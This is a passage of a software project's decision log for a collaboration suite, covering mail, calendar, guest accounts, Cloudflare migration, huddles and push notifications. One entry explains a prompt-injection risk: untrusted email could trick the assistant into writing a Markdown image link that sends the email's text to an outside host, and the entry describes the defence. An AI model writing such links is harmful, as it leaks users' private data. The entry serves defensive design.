  accounts ruling below is retired (read as `native`, removed from the type when guest invitations land).
- **Inviting a guest is its own action** ("Invite a chat guest" in the Admin app, Members), so nobody makes a
  colleague a guest by mistake. The invitation carries the kind; accepting it makes a guest account.
- **A guest uses Chat only.** No address, no mailbox, no Mail, Calendar or Docs. Sharing a document with a guest is
  left out for now (the Share dialog does not offer guests; Docs refuses them) and is to be added later
  (`docs/specs/workspace-admin.md` §10, ruling 8).
- **Google self-registration on any verified domain is later.** For now the domain offered stays the admin's own Google
  login domain (phase 16 §5a).

## 2026-11-09 — Guest accounts: members with no mailbox and no address (operator ruling)

- **A guest has no address**, not an address without a mailbox: an address that bounces is a trap for whoever writes to
  it. `accounts.address` is NULL for a guest and its `addresses` row is deleted. A mailbox kept after an account becomes
  a guest still holds its old address (`mailbox_address`) until the retention sweep deletes it, so no new member is
  handed someone else's mail.
- **Owners and admins pick the kind**, per account or every `member` at once; the owner is always native, and so are
  agents: an agent is brought in to work and its mailbox is part of that, so the bulk action and the default both leave
  agents alone.
- **The default kind for new joiners is an organization policy** (`defaultAccountKind`), `native` for every existing
  organization, so nothing changes until an admin flips it.

## 2026-11-08 — MXRoute is the hosted mail provider, not OpenSRS (operator ruling)

- **MXRoute** (https://api.mxroute.com/docs) instead of OpenSRS Hosted Email: an account exists, the API is a plain REST
  one with an OpenAPI document, and the price fits. The platform spec's §3.5 named OpenSRS as "likely"; the OpenSRS client
  stays in the tree (`MAIL_PROVIDER=opensrs`) but no account was opened.
- **Three provider differences become interface facts** (`packages/edge/src/mailprovider/provider.ts`), not MXRoute
  special cases: a provider may want its own ownership TXT before taking a domain (`records().verification`, the `pending`
  error the consumer retries); a provider may make and keep DKIM keys itself (`managesDkim`: "Set up DKIM" returns its
  record, the directory keeps no key); a provider may have no suspend switch (`suspendsByPassword`: suspend takes the
  password, resume gives a fresh one).
- **The platform zone publishes the provider's TXT itself** before the domain is made at the provider, so a new
  organization's `<slug>.freeflow.im` needs nobody's hand; an organization's own domain shows the TXT in its Domains list
  beside `_freeflow`, and provisioning stops with the record's name until it is there.
- **Secrets**: `MXROUTE_SERVER` (a var), `MXROUTE_USERNAME` and `MXROUTE_API_KEY` (Worker secrets); hosted mail turns on
  with `MAIL_PROVIDER=mxroute` once the Cloudflare DNS token is set too.

## 2026-11-06 — The platform: principals, accounts, grants, the event bus, manifests (docs/specs/platform.md)

- **Principals and accounts.** A principal (person or agent) is separate from an account (one per organization). Mail and
  Calendar are keyed by account.
- **Hosted mail, own calendars.** Every organization has mailboxes at a registered domain from a hosted provider (likely
  OpenSRS), provisioned by the platform; calendars are the platform's own, in the Calendar object, with iMIP only for
  attendees outside it. No mail server, no calendar server; external mailboxes and connected calendars stay secondary.
- **Organizations.** The first person to create one owns it; roles are owner, admin, member; no groups.
- **Agents.** A principal with a required person sponsor; holds accounts only where its sponsor does; otherwise a
  first-class account with an address, a mailbox and calendars.
- **Sharing is grants on objects**, inherited through containers, naming an account, a channel, the organization or a link,
  with roles viewer, editor, manager, owner; evaluated in the owning app's object, indexed in the Org object; one
  organization only in v1.
- **Events are a logical stream apart from the sockets**: one append-only log per organization in its own object, every app
  publishing into it, durable cursor subscriptions read over HTTP (at least once, in order), with socket poke, webhook and
  agent wake as delivery options; `sharing.*` and `calendar.event.added` are the first events beyond Chat.
- **Manifests.** Each app is declared by a manifest; the shell, the registry and the consent page read them.
- **The assistant becomes a kernel service** with its own object per account.
- **Calendar already shipped** (PRs #704 to #712), so phase 4 adds native calendars inside the existing Calendar object
  rather than a new app.

## 2026-11-06 — The assistant's chat loads a picture only from the app or from an image search in that chat

- **Why not every picture.** A reply's Markdown comes from the model, which reads untrusted email and web content; a
  picture address it is tricked into writing (`![](https://x/?<the email's text>)`) would be fetched by the browser and
  carry that data out. So the chat never loaded remote pictures and showed their titles instead.
- **Ruling.** `ChatMarkdown` loads a picture whose address is relative (the app's own: an attached or stored picture)
  or is among the `image_url`s an `image_search` in the same chat returned (`image_search` is in `SHOWN_RESULTS`, so the
  chat has its results; `picturesOf`). The model does not choose those addresses, Brave or the provider's search does.
  Any other picture is a link with its title, and the prompt tells the model which addresses show. Applies to Docs'
  panel, the inline prompt and Mail's panel (same component).

## 2026-11-06 — Mail: sending is asynchronous, answers are written in the conversation (docs/specs/mail-api.md, Writing and sending)

- **Send closes the composer at once** (operator ruling). The message is sent in the background while a toast says
  "Sending…", then "Message sent."; a failure says why with **Open**, which reopens the composer exactly as it was
  (recipients, subject, body, attachments). Checks that need no server (recipients, attachments still loading, size of the
  files) still stop Send inside the composer. The same goes for answering an invitation in Mail and in Calendar: the answer
  shows at once, a toast follows the request, a failure reverts and says why.
- **Reply, Reply all and Forward open inline, Gmail style, on wide screens; the dialog stays on narrow ones** (operator
  ruling). New message and Edit draft stay dialogs. One composer is shared by both frames (`ComposeForm.tsx`).
- **One inline composer at a time** (operator ruling). Asking for another while one has something written focuses that one;
  leaving the conversation moves a written one to the dialog rather than dropping it (there is no draft autosave yet).

## 2026-11-05 — Calendar invitations: iMIP from the person's own mail account, by binding (docs/specs/calendar.md §14)

- A server "schedules" when it is Google or a CalDAV server whose discovery found a scheduling outbox; FreeFlow sends iMIP only
  for the others, so Google, iCloud and Fastmail never get a second copy of an invitation or an answer.
- Answers go from the mail account the invitation came to; an organizer's invitations from the mail account whose address is
  the calendar's. With none, nothing is sent and the API says so (`invitationsSent: false`); a failed email never fails the write.
- The Calendar object reaches the Mail object only by binding (`calendarPart`, `calendarIdentities`, `sendCalendarMail`, which
  checks the message is an iMIP one): there is no route that sends prepared mail.

## 2026-11-04 — FreeFlow Calendar: its own object, CalDAV first, FullCalendar for the views (docs/specs/calendar.md §2)

Operator rulings (2026-11-04) on the suite's fourth tab, built the way Mail was:

- **A separate `Calendar` Durable Object per person** (`idFromName(userId)`, class `Calendar`, migration `v5`), not the Mail
  object: its own accounts (passwords sealed with FLOW_DATA_KEY), rate limits, alarm and timing line, so either app can be
  off without the other. Invitations cross between the two by binding, never by session (PR 2).
- **v1 is the CalDAV driver only**: iCloud, Fastmail, Nextcloud, Radicale and any CalDAV server.
- **Google Calendar in PR 1, through the same CalDAV driver with an OAuth credential** (ruled 2026-11-04, later the same
  day: it is the calendar there is to test with). Google's CalDAV v2 endpoint with a Bearer access token, refreshed from a
  refresh token sealed like a password; an auth-code flow on the Worker (scope `calendar` plus `openid email`, offline,
  `prompt=consent`). The REST driver (free/busy, `sendUpdates`, conference data, push) stays a later option.
- **The cache is complete, not a window**: every event of every calendar in the object's SQLite, recurring ones expanded on
  read; reads never touch the server; the alarm syncs every 60 s while Calendar is in use and backs off like Mail's. Writes
  go to the server first with If-Match, then the cache; the client updates at once and rolls back on failure.
- **Accounts overlay** (unlike Mail): every account's calendars show together; one default calendar per person.
- **FullCalendar (MIT core) renders the views**, behind one component (`CalendarGrid.tsx`), occurrences expanded on the
  server; everything around it is ours. A hand-built grid was considered and rejected: overlap layout, drag and DST are
  where the bugs hide.
- **The assistant may create and change events** on the person's calendars (undoable and visible), never deletes without
  asking; invitations by email (iMIP) only for servers that do not schedule themselves (PR 2).

## 2026-11-04 — Mail's prefetch cache lives in the Mail object; conversations next (docs/specs/mail-api.md, The prefetch cache)

Operator rulings (2026-11-04) on Mail's next pieces:

- **A server-side prefetch cache, in the person's Mail Durable Object**, not in the browser: the newest ~1000 messages
  per main folder (summaries first; bodies in the next change), filled and refreshed by the object's alarm, so lists and
  opens come from SQLite on any device. The alarm runs every 30 s while the person is active and backs off to nothing
  after a day idle; IMAP IDLE is a follow-up, not v1. A folder the alarm synced within 45 s is served as the cache
  stands (no round trip: tabs and folders switch instantly; new mail and other devices' flags show within the alarm's
  30 s); a folder synced longer ago gets one `UID SEARCH` for new mail and a FLAGS check on the request (ruling
  2026-11-04, after the first version checked on every page).
- **Gmail-style conversations across folders** (one row per thread; the pane shows the whole thread, INBOX + Sent +
  Archive): Gmail's X-GM-THRID (and OBJECTID's THREADID) where the server has it, `References`/`In-Reply-To` plus a
  bounded subject fallback elsewhere. Built on the cache, in the change after the bodies.
- **Multiple accounts stay separate** (the sidebar's switcher); no unified inbox.
- The inbox tabs' own cache (`mail_categories`, `mail_sync`) stays as it is; the two are joined, not merged.

## 2026-11-03 — Docs' own MCP endpoint on app.freeflow.im, with its OAuth in the directory (docs/specs/web-mcp.md)

`app.freeflow.im/mcp` is served on Cloudflare, separate from the ChatGPT plugin's `/mcp` (still AWS, on `docs.` and
`mcpdocs.`). The OAuth state is the directory's, since authorization precedes the organization; sign-in is FreeFlow's
session, and consent chooses one organization, which the grant carries. Chosen defaults: `/mcp` serves the newest tools
(version 2), without the ChatGPT app; an agent's new files go in the person's My files in that organization (private,
not Organization files); a token stops at once when its person leaves the organization.

## 2026-11-10 — The ChatGPT plugin's sign-in is handed across from the suite's host

Since the cut-over no new ChatGPT connection had completed: the plugin's OAuth pages (on `docs.freeflow.im`, AWS) sent
people to sign in at `app.freeflow.im` (Cloudflare), whose session cookie never reaches the plugin's host, so
`/oauth/resume` saw no one signed in (17 users connected before Nov 2; the authorize page was hit daily after, with no
session or user made on the server). Fixed without moving the plugin (the 2026-11-03 ruling stands): the plugin's
`/oauth/sign-in` forwards to the Worker's `/api/auth/cross-host`, which gives a signed-in person a one-time key back
to the plugin's host, where the server trades it with the Worker (`/api/auth/cross-host/exchange`, under the edge
secret) for the user and signs them in there. A person new to the AWS server is mirrored into its `users` under the
directory's id (`services/mirrorUser.ts`), so the plugin's data stays AWS's and existing tokens stay valid.

## 2026-11-03 — The ChatGPT plugin stays on AWS; app.freeflow.im is on Cloudflare (docs/ops/CUTOVER_TO_CLOUDFLARE.md)

Ruled by the operator after the cut-over (#659, 2026-11-02): the ChatGPT plugin (Universal Docs: `docs.freeflow.im`,
`mcpdocs.freeflow.im`, `/mcp`, `/oauth/*`) has real users (17 since Oct 11) and its design is to be revisited, so it
stays on the AWS server for now and is not ported. The Worker forwards those hosts to `origin.freeflow.im`.
Consequences: AWS is not retired while the plugin lives there; the plugin's data (`/data/workspace/plugin.db` and its
users' files) is AWS's, while the app's data is Cloudflare's since the import; links from the plugin into the app reach
Cloudflare's copy.

## 2026-11-02 — No users yet, so Cloudflare is one cut-over (docs/specs/cloudflare-migration.md)

Ruled by the operator: nobody is using Flow or MCP Docs, so move as fast as possible. No dual-writes, flags, gradual
moves or read copies. Build on the rehearsal host, import once, switch once. Existing data is still imported.

## 2026-11-02 — Cloudflare spikes: the socket topology and the libraries (docs/specs/cloudflare-spikes.md)

Proposed from local prototypes in workerd, and not yet tried on Cloudflare's network:

- One client runtime with one socket per organization (`/v1/ws?workspace=<id>`). An organization is not "another
  server": a runtime is one origin and one token, and every organization shares both.
- Clients ping and the runtime auto-answers, so objects hibernate. An alarm pings only while an old build is connected.
- Native apps need the socket change before an organization with native users moves.
- `@noble/hashes` for argon2id; `hash-wasm` cannot run on Workers. LiteParse and Tesseract go in a Cloudflare Container.

## 2026-11-02 — The suite's end state is Cloudflare, one Durable Object per organization (docs/specs/freeflow-suite.md §3.2)

Ruled by the operator: the service is strictly multi-tenant with small tenants, so
no central database is needed. Each organization becomes a Durable Object with its
own SQLite and its sockets; blobs stay in R2; a tiny directory (email → user →
organizations, sessions) is the only shared store. Consequences now:

- Organization is the partition key: phase 4 puts `workspace_id` on every Docs row.
- SQLite is the dialect of record for new code; Postgres-only features are avoided.
- Postgres and NATS stay on the box but are not permanent: no RDS, no new NATS use,
  an in-process bus when `NATS_URL` is unset. Docs' metadata does not move to Postgres.
- Identity stays its own small service, the future directory.
- The order from here: phase 3 (the bar, one web app), phase 4 (Docs respect the
  current organization), then the Cloudflare move, Chat first and Docs second,
  then Mail and Calendar on the new runtime. The §5 integrations are dropped.
- **My files is per organization.** A person in company A and company B has a
  distinct private locker in each; a private file carries its organization and a
  private flag, never a per-user store. Files from before organizations are
  assigned to one at migration.
- One Durable Object per **organization**, not per channel: a tenant's sockets,
  members, channel list, unread counts and search live together, so a message
  fans out inside one object; every row keeps its channel id and no hot path
  joins across channels, so a channel can be split out later if a tenant
  outgrows the object.

## 2026-11-01 — The suite bar: one tab per app, Docs and Chat (docs/specs/freeflow-suite.md §2.5)

Designed with the operator on the canvas "FreeFlow Suite Bar" (linked from the spec):

- The bar reads: mark, "FreeFlow", the organization's **name** (no avatar) with the
  switcher behind it | **Docs** / **Chat** | search, Assistant, notifications,
  the account button.
- **One top tab per app**, each with its own left column (Docs its folders, Chat
  its channels). Mail and Calendar sit in the bar now as
  placeholders, grey and not clickable, until they exist. A "Work" hub
  tab holding Mail, Calendar, Docs and Drive under one left nav was considered
  and rejected: it nests three levels (tab, section, folder).
- Search is the left-most of the right group so it can expand in place into the
  free space. The Assistant button moves up from the Workspace header and works
  in both apps. The account menu absorbs Chat's lower-left user block: presence,
  status, My profile, Settings, Log out.

## 2026-11-01 — FreeFlow: Flow and MCP Docs become one app (docs/specs/freeflow-suite.md)

Operator rulings on the suite design, recorded in the spec's §0:

- The suite is **FreeFlow**; its apps are **Workspace** (the editors from MCP
  Docs, email later) and **Chat** (Flow). Flow is the host repo and server;
  MCP Docs moves in as `packages/docs` and becomes a Fastify plugin.
- Flow's workspaces are **organizations** in UI copy; code keeps the names.
- One identity: Flow's users and sessions, carried as a bearer and, for the
  Workspace app's URL-named files, as an httpOnly cookie on the same session.
- The mark is MCP Docs' sheet mark and its blue; Chat's accent is re-pointed.
- Workspace files are private by default; an organization gets a file only by
  an explicit act. Existing MCP Docs files all migrate as private.
- Everything runs on the AWS stack (Postgres and NATS join it); Railway is
  retired. The assistant's self-modifying app-change jobs are retired.
- **Both Slack systems leave Flow before the merge**: the Slack-compatible
  API (this entry's PR) and the Slack connector (next). Mini apps stay. `/api`
  is reserved for the Workspace API.
- The ChatGPT plugin keeps its Universal Docs name and version 1 tools, served
  by the suite at `docs.freeflow.im`; a FreeFlow plugin is a later submission.

Bot users of removed Slack apps are tombstoned, not deleted: their messages
reference them, and history outranks a clean `users` table.

## 2026-09-14 — Web composer dictation uses the browser recognizer (#594, from #593)

- The web composer uses the browser's built-in SpeechRecognition API: no Flow
  speech endpoint, API key, paid SDK, stored audio, or automatic send. The UI
  says the browser vendor may process audio remotely rather than claiming
  on-device.
- One recognizer per browser document. A session locks the draft and commits
  only finalized phrases at the saved selection. Owner change (server,
  workspace, channel, thread, edit target), pagehide, hidden tab, Escape and
  unmount all cancel, so late results cannot reach another draft.
## 2026-09-20 — Desktop client is an Electron shell around the web client

- Electron, not Tauri: one Chromium on every OS, so the desktop client
  behaves like the Chromium web client QA already tests and does not inherit
  the WebKit gaps (mini apps in a frame, screen-share audio).
- The shell bundles `packages/web/dist` and serves it from `app://flow`; it
  does not load the live site. The server and the Slack connector admit that
  origin without operator configuration, and the sign-in handoff treats it as
  a native client (null client origin, `flow://signin` return).
- Sign-in with Google, another Flow server and Slack goes through the system
  browser and back by `flow://` link, as on macOS. Google refuses embedded
  browsers, so this is required, not a choice.
- Windows ships unsigned for now; the SmartScreen warning is accepted.
- No CI tooling: the release will be a local script on the Mac that builds
  all three targets, like `release-macos.sh`. Revisit with a Windows
  certificate.
- Design and milestones: `docs/specs/desktop-electron.md`.

## 2026-09-03 — Agent calls borrow the huddle lifecycle, not LiveKit transport

- A one-to-one agent DM's huddle control starts an ongoing iOS agent call. The
  call is app-owned, survives navigation and sheet dismissal, minimizes to a
  persistent bar, and ends only from an explicit red call control.
- Speech remains the existing conversation protocol: a pause posts the
  transcript as a normal message, the first durable agent reply after that
  exact message is spoken, and listening resumes. Raw audio is never sent to
  Flow or joined to a LiveKit room.
- LiveKit huddles and agent calls are mutually exclusive microphone owners.
  Starting an agent call waits for a current huddle to disconnect; accepting or
  joining a huddle ends the agent call.
- Unlike a LiveKit huddle, speech recognition pauses while iOS backgrounds the
  app and resumes on return. Multi-person agent calls, video and a separate
  voice transcript protocol are outside this slice.

## 2026-09-02 — #469 was the hardened runtime, not the signing identity

The issue's stated hypothesis was that `tccd` auto-denies because the release
is signed with the self-signed "MyChat Dev Signing" identity, whose certificate
only exists on the build machine. That is wrong on both halves, and the record
matters because the wrong fix (buy a Developer ID, re-sign) would have changed
nothing.

The shipped artifact — `Flow-2.2.83-524.zip`, pulled from the live appcast —
is signed `Developer ID Application: BizTrip AI Inc. (76NSMTH84G)`, timestamped,
notarized and stapled; `spctl` accepts it as `source=Notarized Developer ID`.
It validates on any machine, from the stapled ticket, with no keychain trust
involved. "MyChat Dev Signing" belongs to `make-app.sh`'s local path only, and
that certificate is no longer in this machine's keychain either, so local
builds have quietly been ad-hoc for some time.

What actually breaks it: `dist.sh` signs with `--options runtime` against an
**empty** `Flow.entitlements`. The hardened runtime gates the microphone and
camera behind `com.apple.security.device.audio-input` and
`com.apple.security.device.camera`, and refuses them before TCC is consulted —
which is why there is no prompt, no Privacy & Security row, and an instant
`false`. Measured with a probe signed by the same certificate under the same
runtime, varying only the entitlements file:

    empty file       .notDetermined -> requestAccess false in 0.004s -> .denied
    with audio-input .notDetermined -> system prompt shown           -> .authorized

Camera behaves identically. **The general lesson is the one worth keeping: a
capability that only the release path can exercise cannot be validated by
building locally.** `make-app.sh` applies no hardened runtime, so every
developer build worked and every shipped build could not, and no amount of
task-channel QA on this machine would ever have caught it. That is why the
check now lives in `dist.sh`, asserting on the signed bundle, where failing
costs a release instead of a bug report from someone else's Mac.

Corollary ruling: **the "Access Needed" alert may only be raised by a settled
`.denied`/`.restricted`.** `LiveKitSDK.ensureDeviceAccess` returns one `Bool`
for "the user declined" and "the OS declined to ask", and sending someone to a
Privacy pane that does not list Flow is worse than saying nothing. Flow reads
the status itself now (`Support/DeviceAccess.swift`).


## 2026-09-02 — Huddle video (#435) and DM huddles that ring (#436)

Design calls made while building batch 4, kept here because each closed a
question the issues left open.

- **`cancelled` is recorded, but the DM reads "Missed huddle".** The caller
  hanging up before anyone answered is a distinct *fact* — it is in the
  `huddle_invites` row — but from the callee's side it is exactly a call they
  never got to answer. Inventing a fourth transcript line ("Call cancelled")
  would tell them something about the caller's behaviour they have no use for.
- **`unavailable` is a target status separate from `missed`.** Both are
  misses. Only the first is *instant* and produces "X isn't available" for the
  caller, and Track A makes it the common case (no push means a closed tab is
  unreachable), so collapsing the two would throw away the distinction that
  matters most right now. When Track B lands, `unavailable` should get rarer —
  it is a useful measure of how much the ring is missing.
- **Huddle outcome lines count toward channel unread; join/leave lines still
  do not.** The unread query excluded *all* system messages, which is right for
  a courtesy notice and wrong for "Missed huddle" — the only trace a call you
  weren't there for leaves. The exclusion is now by kind
  (`HUDDLE_SYSTEM_KINDS`, shared between the unread query and the poster) rather
  than by "is it a system message".
- **Accept is join.** Answering a ring marks the target answered and then takes
  the ordinary join path for its token; there is no second way into the room.
  This is what keeps "a target who just joins the room without pressing Accept"
  from being stuck ringing forever.
- **The multi-device rule lives in one pure function per client**
  (`lib/huddleRing.ts`, `Support/HuddleRing.swift`), not in the view layer. One
  event type carries the whole lifecycle to everyone involved, so the
  interesting logic is the *reading* — and a laptop and a phone reading the
  same event have to agree. Both implementations carry the same six cases as
  tests. Writing them caught the group-DM bug: keying the ring card off
  `invite.status` rather than the reader's own target row would have yanked the
  card away from everyone else the moment the first person accepted, killing
  the late-join the issue asks for.
- **Turning a camera off mutes its publication, it does not unpublish it.** So
  "is there a publication?" is not "is there video?" — it stays true forever
  after the first camera-on, and the grid never collapses back to the bar.
  Tiles require a live, unmuted, subscribed track. (The Swift SDK's
  `firstCameraVideoTrack` already guards this; the web client had to be taught.)
- **An empty ScreenCaptureKit source list means "permission not granted".**
  macOS does not error when Screen Recording was never granted — it returns no
  windows and no displays. That is the signal the share picker keys its
  Open-Settings path off, which covers both "denied" and "never asked".
- **The grid is capped at 40% of the viewport on web.** A huddle is something
  you have *while* working in the conversation; an uncapped 16:9 share tile
  pushed the transcript and composer off screen entirely. Shares letterbox
  rather than crop — cropping cuts off the edges of what someone is showing.

## 2026-09-01 — APNs polish (#251): push obeys the prefs, and the hour gets a budget

Four questions #251 asked, answered with what the code and the measurements
actually say rather than by turning knobs.

- **The prefs never reached the phone.** `suppressAlertFor` gated the banner on
  web and macOS, but the outbox enqueued and sent every notification row
  regardless — so "mute reactions" and a Do-not-disturb status silenced the
  laptop while the phone in the same pocket rang. Fixed in `pushOutbox.ts` by
  running the same function at **send** time (prefs joined into the hydration
  query that was already running). Shipping the iOS prefs UI on top of the old
  behaviour would have given people toggles that did nothing to the device that
  wakes them up.
- **A muted push still carries the badge**, as `{aps:{badge:N}}` at priority 5:
  nothing displays, but an unread row that the badge stops counting is a lie.
  Deliberately an *alert* push rather than the `content-available` kind —
  background pushes are metered and a muted mention is a new notification, not
  a correction, so spending that budget on the common case would starve the
  corrections that need it.
- **The 30 s coalescing window is right; the hour had no limit at all.**
  Measured through the real module (`test/badgeSyncBudget.test.ts`, time scaled
  400:1): a catch-up burst of 40 reads costs 2 pushes — the window doing its
  job — but an hour of steady reading on a busy workspace cost **119**, and a
  read every two minutes still cost **30**, against an Apple background budget
  documented as "a few per hour". Added a rolling **6 per hour per user** cap
  that *holds* the newest count rather than dropping it; the busy profiles now
  cost 6. Over the budget iOS delays or drops these itself, which is the same
  staleness chosen by something that cannot see which count matters.
- **`apns-collapse-id` was dead code — removed rather than extended.** It was
  set for kind 3 only, and `suppressAlertFor` never alerts kind 3, so no push
  ever carried one. Extending it to the kinds that do push was rejected:
  collapsing *replaces* the previous notification, so a busy channel would show
  the newest mention and silently drop the ones before it, and a tap could only
  route to the survivor. `thread-id` already gives a busy channel one stacked
  group in Notification Center, which is the grouping that was wanted.
- **The 1 h expiry stays.** It bounds how stale a push can be when a phone comes
  back from a tunnel, and it also bounds the badge: an expired push is a badge
  update that never lands. Shortening it trades a rare stale banner for a more
  often wrong badge.
- Also added: a `sound` pref (default on) — `aps.sound` omitted when off, and
  the iOS foreground rule presents `[.banner]` alone — and the iOS
  notification-prefs screen the toggles have never had here, which closes that
  half of the standing Parity gap (macOS still has none).

## 2026-09-01 — APNs push payloads carry the message text (operator ruling)

- `PUSH_APNS.md` § "Open questions for the operator", 1: bodies are AES-GCM
  encrypted at rest, so putting the plaintext in a push hands it to Apple in
  transit. Options were (a) include it, (b) "Alice sent you a message" with no
  body, (c) `mutable-content` + a Notification Service Extension that fetches
  the body on device.
- **Operator ruling (Scott, in #task-248): (a) — include the text, and leave
  the flag enabled.** So `FLOW_PUSH_BODY_PREVIEW` defaults on and stays on;
  it exists as the one-line reversal to (b) should a workspace ever need it,
  not as something to tune. (c) remains the upgrade path if that day comes,
  and is not built.
- Where: `config.ts` (`pushBodyPreview`), `push/payload.ts`
  (`alertStringsFor`). Shipped in #248 / PR #453.

## 2026-08-31 — Socket Mode routing: request/reply, not heartbeat liveness; tickets to Postgres (phase 18 M3)

- The design doc (§3) had app-socket liveness riding the presence heartbeat,
  with the outbox consulting the merged view before choosing socket vs HTTP.
  Implemented instead as **NATS request/reply**: `deliverEnvelope` tries the
  local socket, then requests `app.{appId}.socketmode`; the socket-holding
  replica subscribes (queue group `socketmode`, so exactly one responder) and
  replies with the ack result. The request itself is the liveness probe — a
  "no responders" error means no replica holds a socket, with **zero staleness
  window**, where heartbeat liveness would be up to a beat stale in both
  directions. Ack semantics are unchanged; the outbox stays the retry
  backstop.
- The design doc missed the **connection tickets**: `apps.connections.open`
  may answer on one replica while the WebSocket upgrade lands on another, so
  the one-time ticket moved from an in-memory map to Postgres (0039,
  sha256-only, single-use via `DELETE .. RETURNING`) — hard state, per the
  "soft state gossips, hard state locks" principle.

## 2026-08-31 — Presence event dedup is asymmetric (phase 18 M2 implementation)

- The design doc's rule ("emit only when a local transition changes the merged
  answer") is unsafe against heartbeat staleness — the remote view is up to one
  beat old. Two holes: a stale remote entry can suppress a real **online**
  emission (wrong gray dot until a refetch), and two sockets closing on
  different replicas within one beat suppress both **offline** emissions.
- Ruling as implemented: **online** transitions emit on the *local* 0→1,
  never suppressed (a redundant online event is harmless — presence events are
  idempotent state); **offline** transitions emit on the *merged* answer (an
  offline for a user still connected elsewhere would be wrong, not redundant).
  The offline staleness hole is closed by emitting elected offline events for
  pairs a *snapshot diff* removes from the merged view, in addition to the
  crash-expiry election the doc already had. Duplicate offline events are
  possible and tolerated.
- Where: `presence.ts` header (rationale), `presenceSync.ts` (`emitElected`
  on both snapshot-apply and expiry). Design doc §1 to be aligned after the
  phase-18 M1 doc revision (PR #443) merges, to avoid cross-PR edits to the
  same section.

## 2026-08-27 — Permanent message deletion is an owner/admin moderation power (operator)

- Workspace `owner` and `admin` roles may permanently delete any non-system
  message they can access, including bot/agent messages and existing soft-delete
  tombstones. Regular members retain soft delete for their own live messages.
- Permanent deletion removes the row rather than leaving a courtesy line. A
  thread-root purge removes every reply atomically; a reply purge preserves the
  thread and recomputes its rollup. The server remains the authorization boundary,
  and clients must reconcile Activity, unread counts, attachments, and caches.

## 2026-08-20 — Phase 1 voice huddle rulings

Grilling session ahead of implementing `docs/research/voice-huddle-livekit.md`
Phase 1. See `CONTEXT.md` for the Huddle glossary entry (first use of a root
`CONTEXT.md` in this repo).

- **LiveKit is the source of truth for huddle state**, not Flow's server.
  `huddles.ts`'s in-memory map is a cache of it — server boot reconciles by
  querying LiveKit's REST API (`RoomServiceClient.listParticipants`) for any
  live rooms and republishing corrected `huddle.updated` events, since a
  server restart wipes Flow's map while LiveKit's rooms (hosted separately,
  on LiveKit Cloud) keep running regardless.
- **No TTL-sweep on huddle participants**, unlike `channelIndicators`.
  LiveKit's own RTC layer already detects a dead peer and fires the
  `participant_left` webhook — that's the disconnect-clear safety net. REST
  join/leave is the primary path; there's no "forgot to refresh" failure mode
  to guard against the way a long-running indicator-setter has.
- **LiveKit identity is the bare `userId`**, not per-device/per-tab. A second
  connection from the same user disconnects their first — one live presence
  per person, mirroring Slack Huddles. Flagged as revisitable later if
  multi-device presence turns out to be wanted.
- **Mid-huddle permission loss is a known Phase 1 gap.** Being removed from a
  channel, or the channel being archived, while actively in that channel's
  huddle does not force a disconnect — consistent with the rest of the
  codebase, which never forcibly closes live WS connections on membership
  removal either.
- **Background audio is in scope for iOS Phase 1** (`UIBackgroundModes:
  audio`). An ambient huddle has to survive backgrounding/lock-screen, not
  just in-app navigation, or the "feels like Slack" pitch fails at the first
  app-switch.
- **Access tokens are minted with a 24h TTL.** No refresh mechanism exists yet
  in Phase 1, so erring long avoids a mid-call disconnect.
- **`POST /join` is idempotent.** Calling it while already an active
  participant re-mints a fresh token rather than erroring — this is also the
  reconnect path (tab refresh, network blip).
- **`HuddleMiniBar`'s ✕ actually leaves the huddle** (disconnect + `POST
  /leave`), unlike `OpenInAppBanner`'s dismiss-only semantics — a
  hidden-but-still-broadcasting state would contradict the ambient
  drop-in/drop-out model. Clicking the bar body (not the ✕) navigates to the
  huddle's channel.
- **Work lands as a sequence of ordered commits** (server → web → macOS → iOS
  → docs) on `feature/voice-huddle-audio`, merged as one PR with one
  changelog file — not split into separate PRs per platform.

## 2026-08-06 — Account deletion: owners hand off, never blocked (5.1.1(v))

App Review rejected iOS 2.0 (3) for offering account creation without account
deletion. The server side reuses the last-workspace tombstone (2026-07-21):
`DELETE /v1/me` leaves every workspace, then tombstones the row (kept for
message authorship, email vacated, credentials dropped).

- **Deletion must always complete in-app** (Apple's requirement), so unlike the
  admin removal path there is no "owner cannot be removed" refusal. A departing
  owner's workspace passes to the longest-standing human admin, else the
  longest-standing human member; with nobody left it is simply left empty, the
  same end state the admin path already produces.
- **Tombstoning now also drops OAuth identities and clears avatar/status** —
  previously a Google/Apple re-sign-in could match the dead row by provider
  subject. Applies to the admin removal path too.
- Agents/bots cannot self-delete via `/v1/me`; their sponsor/admin lifecycles
  (removeAgent / deleteApp) remain the only exit.

## 2026-08-06 — Changelog entries move to one file per PR; FEATURES.md is generated

Operator ruling. The union-merge protocol reduced ledger conflicts but never
eliminated them (GitHub's merge button ignores merge attributes, and in-place
edits still mangled silently). The fix is structural: no two PRs write the
same file.

- Every feature/fix PR adds one file to `changelog/`
  (`YYYY-MM-DD-short-slug.md`, format in `changelog/README.md`). CHANGELOG.md
  entry history is frozen — `CHANGES_ARCHIVE_PHASE17.log` closes it out — and
  the live file keeps only the Parity ledger and the archive index.
- `FEATURES.md` is now generated by `scripts/build-features.mjs` from the
  `## Feature` sections of the entry files, plus the pre-switch content frozen
  in `changelog/FEATURES_ARCHIVE.md`. It is gitignored and rebuilt on web
  predev/prebuild and in `make-app.sh`, so it is never hand-edited and can
  never conflict.
- The union driver stays for the two files that remain genuinely shared:
  `decision_log.md` (append-only rulings) and `CHANGELOG.md` (Parity edits).

## 2026-07-30 — iOS artifacts: count everything, read-only, no co-browse (#157)

Three product questions the ticket left open, answered while porting artifacts
to iOS. Recorded because each is the kind of thing that comes back as a bug
report if the reasoning isn't written down.

- **The header badge counts every artifact in the channel, not unseen ones.**
  An unseen count needs per-user last-seen state that no client keeps and the
  server doesn't model. Building it on iOS alone would make the phone and the
  Mac disagree about the same channel, and "what clears it" is then a second
  design problem. If we want it, it's a server-side read model shared by all
  three clients.
- **Link artifacts get the full co-browsing mini-browser on iOS (operator).**
  Proposed shipping them read-only — open in Safari, don't broadcast — on the
  grounds that a stray tap during a scroll would re-point the page under
  everyone on desktop. Scott overruled: *"I think link artifacts should use the
  in-app browser, like macOS does. Otherwise you may as well just share the
  link."* Which is the stronger argument — a link artifact whose whole point is
  that everyone is looking at the same page isn't one if the phone quietly opts
  out. Shipped at macOS parity: address bar, live web view, navigation
  broadcasts. If phone-side accidental navigation does turn out to be a
  problem, the fix is a *shared* one (a follow mode or a take-control gesture),
  not iOS silently diverging.
- **No pin-as-artifact on iOS yet.** Pinning is a separate affordance (message
  long-press plus a naming flow), and the case that made the ticket urgent is
